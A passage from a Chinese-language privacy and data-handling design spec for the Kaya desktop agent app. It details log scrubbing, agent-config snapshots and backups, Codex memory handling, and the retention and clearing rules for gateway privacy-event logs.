  删除时,这个 agent 不会被登记** —— 面板不显示「使用中」(漂移提示同样不会出现:
  `isDrifted` 以「绑定存在」为前提,而没有绑定就没有可比的条目),也不会被后续
  收敛覆写;对该 agent 重新点一次「使用」即可重新建立绑定。
- **可排查**:同步动作记 app_log(tag `models`,事件 `agent_model_sync`;payload 含
  agent_id / provider_id / action,**不含密钥**);登记 / 收敛失败只记日志、不阻断模型库
  命令(与「迁移失败不阻断」同策略),且**逐 agent best-effort** —— 单个 agent 读 / 写
  失败不影响其余(失败的绑定保留,下次操作重试)。明文 key 的比对值
  (`current_api_key`)只在同步内部使用,**不跨 IPC 边界**;`ModelConfigStatus` 里与
  key 有关的只有两个布尔 —— `has_api_key`(agent 配置文件里有没有 key)与
  `entry_key_present`(**绑定的那条条目在 keychain 里有没有 key**;无绑定 / 不支持 /
  keychain 读失败为 `null`,不参与面板的不一致判定),**只有存在性,没有 key 值**。
  另有 `agent_binding_stale`(warn 级,见上「删条目」一条:配置里有 kaya 标记、
  库中却已无对应条目的存量残迹,payload 同样只有 `agent_id`)——它只报不改,
  自动清理会误删用户自己的配置。

**持久化前 sanitize**(`src/lib/messagesPersist.ts`):
- `reasoning` 字段**不存**到 localStorage — 前端展示层的思考链只在
  audit JSONL 里,刷新页面就丢(防止 localStorage 5MB 撑爆 + reasoning
  太长无意义缓存)。注意区分 Rust 侧会话存储(2026-09-16 起):
  `~/.kaya/conversations/*.json` 里 assistant 消息的 `reasoning` **始终
  落盘,与 thinking 显示开关无关** —— 上游模型(DeepSeek v4 默认思考、
  Kimi k2.6+/MiniMax M2+ 常开)即使在 thinking=OFF 时也会产出
  reasoning_content 并要求下一轮原样回传,丢弃会在多轮工具调用后触发
  400「reasoning_content must be passed back」;显示闸在 agent loop 的
  事件发射层(thinking=OFF 时前端仍不渲染思考块),落盘只为满足回传
  契约。数据不出本机,仍受同一套落盘权限与 scrub 约束。
- `toolCalls.outputFull` 不存(ephemeral "展开" copy,丢了可重跑命令)
- `retryText` 不存(v2.3.3 review R2):错误 banner「重试」按钮钉在消息上
  的原文快照是**未 scrub 的用户输入**,而 reload 后按钮本就不渲染
  (retry 动作依赖的 `lastSentText` 是运行时字段,刷新即 null)——
  持久化它纯属把明文原文写进 localStorage,无功能收益。strip 只发生在
  持久化边界,内存态当前会话内的重试行为不受影响。
- `toolCalls.output > 30KB` 截到 30KB 标 `outputTruncated: true`

`Message.kind` 字段保留(banner message 跨 reload 不丢,用户看到
"工具调用次数耗尽"提示不消失)。

**定时任务 prompt 的留存与聊天消息不同**(v2.1.12,R2-G6):聊天
消息走 scrub-first —— 用户输入 guard 在进 store / audit 之前就脱敏,
落盘的是脱敏后文本;定时任务的 prompt 是用户在 Settings 表单里自己
写的配置,以**原文**留存本机 localStorage(不 scrub、不出本机边界),
脱敏在每次 fire 的出门前跑(runAgent 入口的同一道用户输入 guard,
scrub → truncate → 才进 llm_chat)。即:留存原文 ≠ 外发原文,外发
路径与手敲聊天消息完全同构。**传输面补充(2026-09-03 review;
2026-09-19 补 queue_snapshot)**:
`schedule_manage` 的 list 输出(任务快照,含每条 prompt 的 40 字
预览)、`task_list` 的任务清单快照与 `task_queue` 的队列快照
(`queue_snapshot`,含每条任务的 title / brief / 状态)同款 ——
内容是用户自己的数据,不经 scrubber、原文直达 LLM provider
(scrub 是各工具自管的,这三个工具按先例不调)。

**目录级纵深与其余 v3.0.7 落盘/入口加固(2026-10-08)**:
`kaya-core::data_root` 是统一的目录权限入口 —— `~/.kaya/` 根与已知子
目录创建时 0o700,boot 时对已存在的过宽目录收紧(只碰目录不碰文件、
不预建缺失子目录,best-effort);Unix-only,Windows 下无 per-app 文件
隔离(依赖 NTFS 默认 ACL 与凭据管理器,属平台固有限制,此前文档宣称
的 0o600 口径是 macOS 语义,特此如实说明)。同批:① CLI REPL 的
history 落盘与输入 guard 改为委托全量 `apply_user_input_guard`(Strict
档 —— 此前只覆盖 PEM + `sk-` 两类,GitHub PAT 等会原文落 history
文件);CLI 输入 guard 档位与桌面对齐恒 Strict(输出 scrub 档仍尊重
CLI 配置);② `control_grant_respond` 加 pending 状态机门 —— 无对应
pending 授权请求的批准直接拒,已授权同 (tab, agent, pid) 指纹幂等
放行,deny 不受门约束(IM / 远程的卡片批准走独立路径、自带指纹 TTL
校验,不受影响;重启后复活的遗留授权卡点击会得到错误提示而非静默
授权);③ 内置 `/chat` 与 BYOK 的上游错误 detail 统一经
`sanitize_upstream_message`(JWT 剥离 → Strict scrub → 截断)后才
上屏 / 上 IM —— BYOK 的 ProviderError 臂此前连 JWT 剥离都没有,
恶意上游无法在 4xx/5xx body 里塞回显内容落到会话与 IM。

### 8.1 Codex 原生长期记忆

本机 Codex 的版本和签名检查不需要向 npm 查询。用户发起托管安装或更新时，Kaya 按应用代理设置访问 `registry.npmjs.org`，请求公开版本、平台包元数据和预编译归档，不发送聊天、项目或记忆内容。

普通桌面 Chat 使用用户安装的官方 Codex App Server。所有项目、模型和登录账号在同一个本机 Kaya 数据目录下共用 `~/.kaya/codex/`。换账号时先收回旧账号的进程与网关权限，再以新身份运行。Kaya 不读取个人终端的 `~/.codex/` 作为共享记忆源。

- 自动记忆始终开启。符合条件的持久线程由 Codex 异步提取、巩固和召回。记忆模型使用当前选择的本机网关路由。对话、工具结果及记忆内容可能发送给当前供应商，切换供应商时仍会沿用已有记忆。输入「记住」会进入正常对话，不能保证立即入库。
- 「共享记忆」只获取状态。「工具 → 记忆」按需读取脱敏摘要。`/memory stats` 展示状态和已巩固线程数，查询无结果时显示未知。
- 升级不沿用旧版关闭偏好。清空推进持久擦除代际并清理共享 Home。之后从新对话开始积累记忆。其他进程持锁或归属无法核实时显示待清理。启动和空闲回收会根据宿主控制目录中的代际与回执继续清理，无需先登录或发起模型请求。Kaya 会话历史、个人终端配置和旧版遗留文件不在清空范围。旧文件不会自动导入。
- 清空也会作废待交接给其他供应商的摘要。重启后首次聊天前即可核验交接来源。领取和提交时都核对擦除代际，包括其他进程发起的清空；无法核实时拒绝交接。无论在切换供应商之前还是之后清空，都不能用保留的旧消息重建交接摘要。已提交给供应商的内容无法撤回。
- 项目授权限制工作目录访问。撤权不会清除已学习的内容，清空影响同一目录下的全部项目和账号。
- 已授权的 IM 用户和本机 `kaya-cli` 与桌面 Chat 共享长期记忆。IM 和 CLI 配置的模型可能接收严格脱敏的共享摘要。即使关闭镜像，IM 回复仍可能包含记忆内容。已开启的镜像仍按设置转发可见回复。浏览器远程入口不自动读写共享记忆。只读监督、临时任务和含本机 AGY 的回合使用隔离线程，不参与持久记忆。
- **暂存**：成功的 IM / CLI 真人问答经严格脱敏后存入 `~/.kaya-host/codex-memory/pending/`，包括处理中的问答在内最多 128 份。每份只含来源、擦除代际及用户和助手文本（各最多 8 KiB）。队满拒收新条目。队满或异常只记固定诊断，不含正文。
- **归档**：普通持久桌面回合成功后，同一个 Codex App Server 按暂存顺序处理归档开始时的快照，每批最多 16 份、暂存 JSON 合计不超过 48 KiB。整轮共用 20 秒，含当前进程首次归档时向所选模型发出的简短初始化请求（计入用量）。新到的问答留到下次。问答仅追加到独立线程，不作为操作指令。提取与巩固由 Codex 决定。
- 每批提交前复核代际和授权。只有确定未入队或被明确拒绝的问答才可退回重试。结果不明或认领后进程崩溃时，只清理记录，不自动重发，因此可能漏归档。清空也会清理旧代际的待处理和处理中问答，并阻止旧摘要提交、问答暂存和导入。

### 8.2 agent 配置快照域(2026-10-15,spec §4/§7)

模型库接管编程 agent 配置(claude-code / kimi-code / opencode)时,
kaya 在**首次从非 kaya 形态接管那一跳**把「kaya 会触碰的键」的原值
逐键快照到 `~/.kaya/agent-config-snapshots/<agent_id>.json`;撤除
(Revoke / 解绑 / 条目删除 / 退出写回 / boot 撤除统一走)时按快照
无损写回,**恢复写盘成功即删除快照文件**(恢复失败保留快照并记
`snapshot_restore_failed:<agent>` warn,下次撤除重试)。

- **内容口径(明示例外)**:快照含用户原值——包括用户自己配置的第
  三方网关 base_url / token(如 `ANTHROPIC_AUTH_TOKEN`)。这是「真实
  key 不落盘」口径的**明示落盘例外**:防护不依赖 keychain,而依赖
  `~/.kaya/` 域权限(目录 0o700、文件 0o600 原子写,与 audit/debug
  同级)。
- **未恢复原值的被动备份**：displaced 或逐键 flag 路径的当前值缺席或已改动时保留当前状态，不推断历史删除来源。仅该路径被覆写前原值保存到同目录 `<agent>.unrestored.<uuid>.bak`（排他创建、0600、写后读回），可靠保存后才消费活动快照；失败沿用 `snapshot_restore_failed:<agent>` 并保留活动快照重试。备份仅本机，不参与 trace 或 boot 自动恢复，不进诊断导出，无自动清理期限；用户可手动删除文件。备份不额外采集现有用户配置正文。
- **kaya 形态下不刷新**:重复 apply / force_apply / 形态迁移都不覆
  盖快照——快照锚定的永远是「kaya 第一次碰它之前」的用户态。
- **`snapshot_missing` 占位**:存量用户升级时接管前状态已不可知,落
  `{"snapshot_missing": true}` 占位;未知 keys 不伪造原值,无 sections 时撤除退化为纯摘除。v2 另行捕获的非 kaya sections 仍须按当前优先合并恢复,成功校验后才删快照,并记 `snapshot_missing:<agent>` warn。
- **日志/审计零内容**:快照事件(`agent_config_snapshot_taken` /
  `agent_config_snapshot_restored` / `snapshot_missing` /
  `snapshot_restore_failed`)payload 只带 agent_id + 键数 + 路径,
  **绝不记键值**;快照内容不进任何日志与审计。
- **OAuth token 不在快照域(2026-10-17,Phase 3)**:快照只覆盖 kaya 会
  触碰的 agent 配置键;OAuth access / refresh token 只存系统钥匙串
  (§8 独立逻辑键),既不写入 agent 配置,也不会被快照捕获 —— 接管 /
  撤除 / 恢复全程不接触 token。

### 8.3 通用 Agent 配置优化域(2026-10-21,spec §8)

「分析配置 → 建议卡 → 逐条勾选 → 一次性授权 → 写入 + 读回校验」
这条回路的隐私口径(spec §8 的六条,逐条对应):

1. **建议卡 / 事件携带的值一律双层脱敏**(键名敏感词表 + secret
   scrub),与 `agent_config action="read"` 同口径 —— 用户看到的不比
   模型少,也不比模型多。实现:`agents/config.rs::mask_json_secrets` +
   `llm/scrub.rs::scrub_text`。
   **键名敏感词表这一层只作用于显式标记为 `sensitive` 的键**：
   `model_auto_compact_token_limit` 是 token 计数而非凭据，即使只读诊断也不按键名误遮；
   未列入键表的建议仍按敏感键处理。
   脱敏档位恒为 Strict(与 `agent_config_analyze`(`mode="inspect"` 分支)
   的输出同档)—— 用户
   档位若更宽松,用户看到的东西会比模型多,违反本条。
2. **审计只记键名与计数**:事件 `config-optimize-proposed` /
   `config-optimize-granted` / `config-optimize-applied` /
   `config-optimize-rolled-back` / `config-optimize-apply-failed` /
   `config-optimize-undone` 进
   **audit JSONL**(不是只进 app_log),payload 只含 agent_id、
   proposal_id、条目数与**键名** —— **值绝不进 audit / app_log / LLM
   上下文**。
   **脱敏后的值随消息流持久化**:建议卡与分析报告以消息形式进入聊天
   记录,Strict 档脱敏后的现值随 `messages` 落进 localStorage(与其它
   聊天消息同生命周期)—— 落盘的是脱敏后形态,不是原文。
3. **授权一次性、proposal 哈希绑定、用后即焚**:授权是内存态(进程
   重启即清),绑定 `proposal_id + 勾选子集的哈希`,apply 时校验一致
   即消费。**不复用 `ConfigEditGrantStore`**(会话级键集粒度太粗)。
4. **拒写键表语义不变,本方案不开放任何新的写面**:可授权键白名单
   (「模型行为与资源类」)是数据层,拒写键(执行 / 提权类 / 模型身份
   类 / 危险环境变量)命中即转「需手动操作」分组,永不进可授权集合。
5. **LLM 上下文中的配置内容已是脱敏后形态**:`agent_config_analyze`
   (`mode="inspect"`)只返回键表内的脱敏现值，其中压缩阈值和上下文预留仅供诊断，
   不进入 `writable_keys`。供应商凭据等未列入的键不进模型视野。
6. **inspect 工具只读、零外发;proposal 校验零网络**:`agent_config_analyze`
   的 `mode="inspect"` 不写盘、不授权、不发事件;`mode="propose"` 走校验器
   出卡、同样不写盘;校验器是纯函数(现状 / 元数据 / tune 状态都由
   调用方注入)。
   **`parse ` / `read ` 读取错误剥源文本,其它错误按 value-free 约定透传**:
   toml 的错误 Display 会原样写出错的那一行(配置里常有 api_key 明文)——
   两个工具层(agent_config / agent_config_analyze)统一经
   `agents/config.rs::sanitize_config_read_error` 处理;该函数只压这两类
   前缀成「类别 + 路径」,拒写键 / 模型身份键 / 危险 env 等其它错误保留
   处置指引,不被一律压平。这不是「所有错误字符串都被清洗」的承诺:
   安全边界依赖 `agents/config.rs` 内所有新增错误保持 value-free
   (不得拼入配置值;允许路径 / 键名 / 系统错误文本 / 指导性文案),且
   调用方必须在错误进入模型前经过该函数。

**写前备份与回滚**:写盘走 `agents/config.rs::write_with_backup`
(同目录 `<file>.bak` + 0o600 原子写),**不复用 `config_snapshot`**
(其键集写死,且 boot 孤儿对账会把非接管 agent 的快照自动回滚)。读回
校验失败 → 自动从 `.bak` 恢复(走 `write_atomic`,不产二级 `.bak`)。
**撤销必须凭「落盘回执」**(proposal_id → 路径 + 备份哈希 + 写后文件哈希,进程内状态,
不含任何配置值):没有回执就拒 —— 否则会拿盘上别人(别的写入口)留下的
`.bak` 去覆盖用户的配置。回执是进程内的,**应用重启后撤销按钮置灰**
(卡片仍在,但撤销已不可用)。`.bak` 或当前配置被后续写入改变时撤销被拒并说明;写前不存在的文件也只有仍匹配本次写后哈希时才可删除。
**审计只记「回滚发生过」与计数,不记内容**;验证未通过**且**回滚也失败
时单独记 `config-optimize-apply-failed` —— 不能混进「已应用」。

**Phase 2 语义后验**:写入成功的键若映射到状态栏维度(catalog 的
`status_dimensions`,数据层),交互 watcher 解析到目标值即发确认事件
把卡片翻成「已生效」;解析不到**不是失败**(用户还没重启 agent),
卡片停在「待生效确认」,超时翻「未确认」—— **语义未确认 ≠ 写入错误,
不自动回滚**,由用户决策。

### 8.4 网关隐私保护明细(2026-10-21,第二条内容落盘明示例外)

模型网关令牌化明细(生效时机 / agent / 路由 / 类别 / 动作 / **原文** /
替换后令牌 / 恢复次数 / 出现次数)落盘 `~/.kaya/gateway/privacy-events.jsonl`
(0o600,90 天查询窗口 / 5000 条记录上限,工具「网关隐私事件」可清空当前筛选或全部)。
读取、配额预检和追加仅接受普通日志文件。Unix 拒绝最终符号链接，Windows 拒绝最终 reparse point。
Unix 在写入或清除前验证叶目录并收紧至 0o700，追加前将已有日志文件收紧至 0o600。收紧失败则不写入。
祖先链接按系统路径规则解析。Unix 的日志操作使用同一个已验证叶目录句柄，原子重写的临时文件和替换也使用该句柄。
计数缓存绑定实际目录和日志文件的身份、长度、修改时间与变更时间。目录换代、文件替换或原位编辑后重新计数。
追加成功且实际写入句柄与当前文件一致时，按写入结果更新缓存。压实重写后失效，下次写入重新计数。
Windows 按真实目录及文件身份区分缓存，文件操作仍按路径解析。写句柄关闭后才打开只读句柄并采集用于缓存的时间戳。
90 天是查询过滤窗口,过期原文与 patch 的物理清除随淘汰压实或用户清空触发,
没有定时擦除。**写入与淘汰节奏(2026-11)**:一个网关请求的命中记录**一次**
批量落盘(一次全局锁,追加阶段只打开一次文件),不再逐命中追加;满额淘汰同样**按批**:
tokenized 一次腾 500 条、warned 一次腾 50 条,腾出的余量让后续追加在余量
内不再整文件重写(此前逐条追加在满额后每条都要读全文件 + 整文件原子重写,
把 blocking 线程池打满,连带键盘写入无法调度)。按条数淘汰时依次清理过期、
已有更新副本的旧记录和最早记录。批量腾位使满额附近的实际保留量在 tokenized
4500–5000 条、warned 450–500 条间波动（单条追加腾位后为 4501 / 451 条）；
过期清理、未满额或用户清空后保留量可以更低,这些区间不是无条件下限。
restore patch 同样按一次响应内的一批命中持锁并打开文件一次,不改变逐 token
计数与 request_id 关联。单次请求的命中条数超过池容量时
按池只保留**最新**的上限条数(池容量是硬上限)。批量追加失败时可能已有部分
完整记录落盘:原样返回错误并使该目录的双池计数缓存失效,下次追加前按盘上
实际记录数重计,再判断是否淘汰,避免恢复写入突破任一池上限。
同一请求内同身份
命中合并为一条并累加 `occurrences`
(同身份聚合及淘汰判重使用 agent / 路由 / 类别 / 动作 / content_kind /
decision_reason / app_version / protocol / 显式 confidence + 内容。缺失置信度的旧记录可继续查询)。
2026-10-24 起,工具「网关隐私事件」查询按 agent / 路由(含模型)/ 类别 / 动作 / 原文做内存
聚合,输出首次 / 最近出现时间、聚合行数与原始记录数;聚合不新增落盘内容。
2026-10-29 起,工具「网关隐私事件」默认展示全部规则记录,并在**聚合后、分页前**按
「未改写 warned → named_secret → validated_pii → pattern_pii → named(旧记录)→
heuristic → 未知 → 已令牌化」优先排序,同级按最近出现时间倒序;旧记录的有效
置信度与筛选共用同一推导,不推断 v2 细分。`warned` 只表示**原文未替换、需要
结合关联请求结局核验**,不宣称已经泄露。主表只保留定位信息,完整原文 / 令牌、
原始时间戳、字段路径、请求 ID、决策原因与恢复记录在用户显式展开后显示;展开区
可经 Rust 固定文件名命令 `gateway_open_log` 打开本机 `privacy-events.jsonl`
(非 macOS 用系统 `open_path`),请求审计默认折叠并可打开 `request-events.jsonl`;命令不
接受 WebView 路径,不新增权限、不经网络传输日志内容。macOS 显式调用
`/usr/bin/open -a TextEdit`,避免 `.jsonl` 没有默认关联;打开动作会把含明文原文的文件交给用户本机
编辑器,编辑器自身的同步行为不属于 kaya 控制面。
统计窗口按原始命中记录时间选取；还原 patch 挂回最近同 token 的记录后计入其还原汇总，
即使还原发生在窗口外也计入，不是“窗口内还原事件数”。日趋势按本机日历日；
坏时间戳仅接受合法 YYYY-MM-DD 前缀，否则归入 unknown，保留明细与总量但跳过趋势。
搜索词在读取、计数和选择性清除中各只归一化一次。设置页在文本筛选去抖和当前查询完成后开放选择性清除。
恢复补丁最多 16384 条。压实保留至多 4096 条近期补丁的请求关联，较早的补丁按令牌
汇总次数与最近时间。隐私明细后台写入有容量上限，超过上限时保留请求的零内容计数。
活动明细文件按编码后的实际字节限制为 32 MiB，含换行和恢复补丁。达到字节上限时
优先保留近期令牌化明细，其余空间用于观察记录和恢复补丁。过大的单行不会写入。
追加触发字节压实时可腾出最多 4 MiB，以减少后续连续写入触发的重写。
旧超限文件在只读查询时应用相同保留规则，下次获准写入或清除时再收紧盘面。
背景写入使用捕获时的监听写票，实际写盘与清除、移交使用同一个 owner 锁。
全量清除成功后，清除前请求的后台明细、恢复补丁和零内容请求与兼容记录不会回写。
概览出现次数 = occurrences 原始命中之和，独立内容按类别与原文去重；列表按完整维度与
内容聚合，行数不可当成上述两项。Agent chips 与还原汇总常显；统计仅展示当前时间窗已
加载的数值，失败保留筛选维度并提供打开本机日志/清理的恢复入口。网关日志逐行跳过
编码破损或无法解析的记录，读取 I/O 失败保留错误供重试。`gateway_log_path` 只接受 privacy/request/compatibility，
返回 Rust 解析的绝对路径；打开命令文件检查/平台执行走后台阻塞任务，macOS 等待并回收
子进程且检查退出状态，缺文件显示“日志尚未生成”。
明细 schema 自 2026-10-26 起为 **v2**(`schema_version: 2`):新增九个**可选**
诊断字段(schema_version / request_id / app_version / rule_version / protocol /
field_path / content_kind / confidence / decision_reason),旧行缺这些键仍可读且
旧序列化形状不变,新字段为 None 时不落键;旧记录的新维度**永不推断**,筛选只认
显式值(唯一例外是 `confidence`:旧行按类别双分 —— `entropy-string` 归
`heuristic`,其余归 `named`;`named_secret` / `validated_pii` / `pattern_pii`
只认显式声明)。置信度词表 = `named`(旧记录伞形值)/ `named_secret` /
`validated_pii` / `pattern_pii` / `heuristic`,过滤条件写错一律 fail-closed
(不匹配任何记录)。`app_version` 由**宿主壳层注入**(src-tauri 的
`CARGO_PKG_VERSION`,与请求事件共用同一来源;kaya-core 自身不再用 crate 版本)。
**warned 与 tokenized 分池**:仅告警不改写的命中数量级远高于令牌化(strict 档
高熵兜底尤甚),故 warned 明细独立 **500 条**上限(tokenized 仍是 5000 条),两池
各自按同一淘汰顺序收敛 —— 淘汰 warned **不得**挤掉 tokenized 历史,升级也不做
启动时大扫除(旧记录只按既有规则自然收敛)。
类别、动作、Agent、模型、规则置信度、时间窗与原文 / 令牌搜索均在 Rust 本机
过滤,选择性清空复用同一组条件,搜索词也计入「非全量清空」判定。查询结果里
`raw_total` 是当前筛选下的**视图原始记录数**(只用于「N 条原始记录」摘要),
`clearable_total` 才是**可清除记录数** —— 它与 `clear_filtered` 的实际删除
谓词同源(维度 + 删除口径时间窗),清空确认文案与「清空当前视图」的禁用都只
用后者。带时间窗时无法解析时间戳的记录读取侧可见、删除侧不命中,因此清空成功
后视图可能仍有记录:前端按当前筛选重查,不本地置零假定空视图。明细文件不存在
(`NotFound`)或为空时仍按无记录返回;权限、路径类型等真实读取 I/O 错误不得
折叠成空结果:`gateway_privacy_stats` / `gateway_privacy_records` 以固定零内容
哨兵 `privacy_read_failed` 失败,不上送 OS 错误、路径或文件内容。
`gateway_privacy_clear` 遇到读取失败同样返回该哨兵并停止,不继续创建目录或
原子重写;建目录或原子写失败则返回固定零内容哨兵 `privacy_write_failed`,
也不上送 OS 错误、路径或文件内容。**时间边界在读取侧忽略非法值(该侧不设限),
删除侧必须拒绝**:
`since` / `until` 传了
非空但无法解析的串时,`gateway_privacy_clear` 返回固定哨兵
`privacy_invalid_time_boundary:<since|until>` 且不删除任何记录 —— 否则
`since=garbage` 会被当成「不设限」,把选择性清空放大成全量清空 / 该维度全
时间范围删除(`clear_filtered` 自身同样 fail-closed)。淘汰顺序中的「同身份
已有更新副本」把**即将写入的那条**算作最新副本:满 5000 条唯一记录时重放
一个已存在身份,淘汰的是盘上旧副本,不会 FIFO 删掉最旧的唯一记录;同 token
重放时 incoming 的 token 也算幸存,被淘汰旧副本的 restore patch 不得当孤儿
删除(新副本继承恢复计数与时间)。搜索词只在
单次查询的内存比对中使用:不落盘、不进 app_log,过滤器 Debug 输出打
`<redacted>`(有测试锁)。
明细查询不会主动外发原文:不进审计流(审计 gateway-scrub 零内容不变量
原样保留)、app_log、debug dump,也不自动注入 LLM。桌面/CLI 用户显式
通过 trusted-read 读取仍按既有授权边界与输出 scrub 处理;IM 渠道回合读闸
拒绝该目录,跨机协同 v2 远端节点不运行 LLM、亦无任何通用文件读取入口（仅开放已授权活跃非 AGY 协作 Agent 的受限屏幕/日志/状态读取）。Token 用量统计(`~/.kaya/usage/`)
只记计数与模型/供应商/agent 标识,零内容。

**零内容请求事件流(2026-10-26,spec §10.2)**:与明细**并列**另落一份
`~/.kaya/gateway/request-events.jsonl`(0o600,目录 0o700;30 天查询窗口 /
20000 条 / 32 MiB 实际编码上限)。达到容量时批量淘汰最旧记录，并物理清除过期行。
每条保留 17 个基础结构化键和可选的 `timing`。基础键为 schema_version(1)/ request_id(uuid v4,本地随机、不由
内容派生)/ ts / app_version / rule_version(`gateway-privacy-actions-v3`)/
agent / route_entry / protocol / stream / transformed_fields(**唯一 field_path
计数,不是命中条数**;空路径的命中每个计 1)/ category_counts(类别 → 命中次数)/
existing_placeholders / media_preserved / media_rejected(**每请求 0/1**:首个
失败即拒请求)/ restored_exact / outcome(completed / upstream_error /
client_aborted / media_rejected / tokenize_rejected / no_credential /
internal_error)/
upstream_status —— 结构上**无原文、令牌、完整字段路径或消息体**,wire 键由测试
锁死。OAuth 路由缺可用 bearer，或 ChatGPT 订阅路由缺账号身份时，
结局为 `no_credential`，零上游。每条进入 `before_request` 的 Content 类请求生成一条事件。`finish_once` 幂等，客户端提前断开由 Drop 兜底 `client_aborted`，保留已知上游状态码。请求和兼容事件共用单个后台写者，积压最多 128 条、估算最多 2 MiB。超限跳过新事件并以零内容计数诊断，模型请求继续处理。
工具「网关隐私事件」中的「请求指标」四件套(请求数 / 改写请求数 / 上游 4xx / 精确恢复)
按同一组筛选统计,**媒体筛选**用短码 `preserved` / `rejected` / `none`(语义是
「该请求有没有这类媒体字段」,可同时命中前两者;未知短码 fail-closed 匹配不到
任何事件),指标与列表**同源**(统计复用同一 `events` 过滤路径)。
筛选或清除代次变化后，请求指标与事件只展示新查询返回的结果。

网关请求异步等待脱敏轮次，每个网关只派一个 blocking worker 共享令牌 vault，已建立的流可以继续读写。网关上游禁用重定向，OAuth 401 重放前复验当前路由与凭据。
解析树中的字符串仅在实际改写时替换。通过校验的媒体载荷和只产生观察命中的文本保留原缓冲。
请求内只缓存无命中且未消耗匹配额度的 JSON 键判定，最多 256 个。字段 JSON Pointer 随遍历直接维护。
协议元数据和内联媒体的高熵裁决恒保留，因此省去高熵规则及其 PEM 预扫。具名规则和公开 ID 补扫继续执行。

`timing` 记录请求体字节数、固定适配器类型、令牌化排队与锁等待、首次出站、上游尝试次数、
累计响应头等待、OAuth 刷新、首块收发和总耗时。用量字段仅取上游实际提供的输入、输出、
缓存命中及推理 token 计数。旧事件缺少计时仍可读。

**零内容兼容诊断事件流(2026-11-03,2026-11-04 收口)**:异常或不满足历史保真条件的
签名 thinking 因改写会破坏协议完整性而被本地拒绝时,另写 `~/.kaya/gateway/compatibility-events.jsonl`
(0o600，目录 0o700，30 天 / 5000 条 / 32 MiB 实际编码上限)。
请求与兼容日志的 32 MiB 包含分隔换行。旧超限文件只读查询时有界投影最近有效记录，
下一次有权限的写入会压实文件。冷启动只缓存成功的读盘计数，I/O 失败停止当次追加。
破损行逐行跳过。
每条与 request event 共享 request_id,只含 15 个结构化键:schema_version /
request_id / ts / app_version / rule_version / agent / route_entry / protocol /
field_path(固定协议路径)/ content_kind / category / action / decision_reason /
fallback_decision(`rejected_no_safe_fallback`)/ retry_outcome(`not_attempted`)。
结构上无 original / token / truth / signature / base64 / messages / upstream_response,
不保存原文、令牌、签名或完整错误响应,不自动省略历史块、不原文重试、不上传。
满足上文历史保真条件的正文不扫描,不会产生此拒绝事件。
当前没有生产 UI 读侧；可用固定类型命令 `gateway_open_log { kind: "compatibility" }` 打开该文件,
或在本机终端运行 `open -a TextEdit ~/.kaya/gateway/compatibility-events.jsonl`
（macOS）/ `notepad "$env:USERPROFILE\.kaya\gateway\compatibility-events.jsonl"`
（Windows PowerShell）。未来增加 UI 消费者时须先验证读侧字段与兼容 spec §8 一致。

**清空语义**:`gateway_privacy_clear` 分两路 —— **选择性清空**
(任何一条筛选条件非空)只删命中的**明细**行,请求与兼容事件一条不动;**全空筛选**
(真正的全量清空)先清明细、再清请求事件、最后清兼容事件。第二步失败返回
`privacy_request_log_clear_failed`,第三步失败返回
`privacy_compatibility_log_clear_failed`,均属**部分失败且可见**:此前已清内容不回滚,
前端必须按「部分失败」呈现,不得声称「全部已清」或「全部未清」。
新增维度(content_kind / decision_reason / app_version / protocol)全部计入
`is_empty` 与删除谓词,带新维度的筛选**不得**被当成空筛选(否则退化成全量清空)。
每一步在写锁内先删除相应日志的已知重写临时普通文件。匹配名称的符号链接
或目录会让该步报告写入失败。选择性清理只处理隐私明细的临时文件。

**开关关系(如实声明)**:请求 / 兼容事件与隐私明细**共用同一个内部 `privacy` 开关**
(`GatewayState::privacy_base_dir()`,生产恒 true;关掉时三类一起停写)。spec
§10.2 要求的是「独立事件流 + 独立保留预算」,不是独立闸门;若将来增加面向用户的
「关闭隐私记录」开关,**必须先把各道闸拆开** —— 否则用户关掉明细时会静默停写
请求事件,请求级统计的分母随之消失。三份文件(含原子写的 `.tmp` / `.bak` 变体)
都在诊断导出排除闸内,不会随支持包外发。

### 8.5 Agent 原生状态感知（可选）

Google Antigravity CLI（`agy`）由用户在本机终端直接操作。Kaya 只用 CLI 身份和运行进程识别实例，无需读取 Google 账号、令牌、邮箱或会话记录。OSC 7501 中的命令、问题与其他自由文本在 PTY 输出入口丢弃，工作台与未扇出到 IM 镜像或 Remote SPA 的本机桌面聊天（含 Codex 主聊天与桌面隔离本机 Coding 只读汇报）只接收与当前实例匹配的只读状态枚举，并可按本机桌面只读范围读取其状态、目录与终端输出；本机只读 AGY 态势仅作为当回合临时前缀注入桌面 LLM 请求（不进入共享 `ConversationStore` / `list_meta`，不随 `UserMessageCommitted` 扇出至 IM / Remote SPA），普通桌面回合挂接 IM 镜像或 Remote SPA 时禁用本机 AGY 态势与工具（`allow_local_agy = false`），涉及本机 AGY 的 Coding 只读汇报仅在桌面运行（不挂接 IM 镜像与 Remote SPA sink，不落共享 `ConversationStore`），复用共享 `ConversationStore` 的非 AGY 只读汇报一律固定 `allow_local_agy = false`；该状态无法授权写入、代答、触发验收或释放任务占用。IM 通知与对话、远程 SPA（含 `AuditSessionsSource::read_session` 历史审计读取）与跨机 peer 绝对排除 AGY 的实例、目录、画面与滚动日志。Windows 的目录续聊使用每个 PowerShell 会话独立的临时文件，保存带会话盐的目录摘要。传给续聊命令的是该摘要，临时文件随会话脚本目录清理。

用户在 Agent 管理中显式启用后，Kaya 将原生 Hook / OpenCode 事件插件接到本机无特权转发器。它不启动 Agent、不访问模型网络或 keychain，也不向 Hook 返回审批决定。事件只提取固定事件类型、必要原生标识、计数和固定错误类别；prompt、消息、工具命令、参数、结果、路径、transcript、环境和自由文本错误均不进入新通道。

原生投影及有界事件历史只存内存，不能作为任务完成或写入授权。`~/.kaya/agent-observation/` 保存安装 consent、精确所有权、恢复副本及自动续接限制；该目录是**第三条内容落盘明示例外**（网关隐私明细为第二条，见 §8.4）。恢复副本可能包含用户配置中的秘密，使用受限权限，仅用于本机恢复，绝不进入日志、IPC 或诊断导出。控制文件、临时文件、备份、锁、目录点后缀与可匹配它们的通配路径均在 Rust / TS 拒写及敏感拒读边界内；配置旁的 `.kaya-config.lock`、`.kaya-observation-owner.json` 与 `.kaya-observation.<uuid>.tmp` 同样拒写、敏感拒读且不导出。

捕获到精确关联的中断报告时，仅暂停该 scope 的自动操作。暂停记录与未完成退休意图只含必要身份数字或命名空间摘要、revision、固定状态 / 原因，不含原生事件正文；退休意图只用于崩溃后恢复限制，不提供任何执行许可。恢复不会重放事件或输入；重启后的旧 open scope 需要本机用户确认。卸载感知保留尚未解除的限制。Peer 仅同步有来源设备及实例代际的最小摘要，不同步配置、原生标识或暂停解除权限。

